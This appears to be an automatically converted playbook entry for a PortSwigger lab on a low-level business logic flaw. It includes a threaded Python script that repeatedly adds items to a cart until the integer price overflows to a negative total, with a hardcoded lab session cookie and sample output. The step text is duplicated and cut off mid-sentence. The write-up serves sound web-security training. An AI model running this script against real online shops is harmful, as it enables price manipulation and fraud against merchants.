---
id: challenge-low-level-logic-flaw-e52ea5
name: Low-level logic flaw
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Low-level logic flaw! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [low-level logic flaw, general, unknown, low-level, logic, flaw]
tools: [python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-0ea3c0b2c249
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Low-level logic flaw

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-0ea3c0b2c249.json` (`TECH-A5BF08ECC4D7D477`)
**Source validation:** `imported`

## When to use

- Low-level logic flaw
- general
- Unknown

## Steps

### 1. Exploitation

Home page: Login as user wiener: Let's try to buy the leather jacket! When we clicked the Add to cart button, it'll send a POST request to /cart, with parameter productId=1, redir=PRODUCT and quantity=1. Let's forward that request and check out the /cart page: We can see that the leather jacket has been added to our cart. Now, what if we send the quantity value to a negative value? Like -2: Hmm... It doesn't have a negative quantity of products. In the Add to cart button's HTML form, we can see Documented artifact: Add to cart

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Business-Logic-Vulnerabilities/BLV-5] └─# python3 exploit.py [*] Total price = $1323630.00 [...] [*] Total price = $21310443.00 [*] Total price = -$21374503.96 [...] [*] Total price = -$64060.96 [*] Total price = $200665.04 [...] [*] Total price = $1127206.04

### 2. Exploitation (command 2)

Home page: Login as user wiener: Let's try to buy the leather jacket! When we clicked the Add to cart button, it'll send a POST request to /cart, with parameter productId=1, redir=PRODUCT and quantity=1. Let's forward that request and check out the /cart page: We can see that the leather jacket has been added to our cart. Now, what if we send the quantity value to a negative value? Like -2: Hmm... It doesn't have a negative quantity of products. In the Add to cart button's HTML form, we can see

```python
#!/usr/bin/env python3

import requests
import re
from threading import Thread
from time import sleep

def sendAndGetRequest(url, cookie, data):
    # Send a POST request to /cart, which buying 99 quantity of the leather jacket
    requests.post(url, cookies=cookie, data=data)

    # Send a GET request to /cart, which fetches all the text in that page
    requestGetText = requests.get(url, cookies=cookie).text

    # Try to find the total price
    try:
        # Find pattern $1234.00 or -$1234.00
        matchedTotalPrice = re.findall(r'(\-?\$[0-9]+\.[0-9]{2})', requestGetText)
        print(f'[*] Total price = {matchedTotalPrice[2]}')
    # If couldn't find the total price, display the total price to $1337.00
    except IndexError:
        print('[*] Total price = $1337.00')

def main():
    url = 'https://0aff007003e8750ec056ea21007000ed.web-security-academy.net/cart'
    cookie = {'session': 'EFLAO76m0lWVnRY8CykNMObFTksFmX9B'}
    data = {
        'productId': '1',
        'redir': 'PRODUCT',
        'quantity': 99
    }

    # Create 350 jobs
    for job in range(350):
        # Create each thread to run function sendAndGetRequest(url, cookie, data)
        thread = Thread(target=sendAndGetRequest, args=(url, cookie, data))
        # Start the thread
        thread.start()
        # Sleep 0.2s to prevent max retries exceeded with url error
        sleep(0.2)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Business-Logic-Vulnerabilities/BLV-5] └─# python3 exploit.py [*] Total price = $1323630.00 [...] [*] Total price = $21310443.00 [*] Total price = -$21374503.96 [...] [*] Total price = -$64060.96 [*] Total price = $200665.04 [...] [*] Total price = $1127206.04

## Placeholders to review

`POST`, `GET`, `PRODUCT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
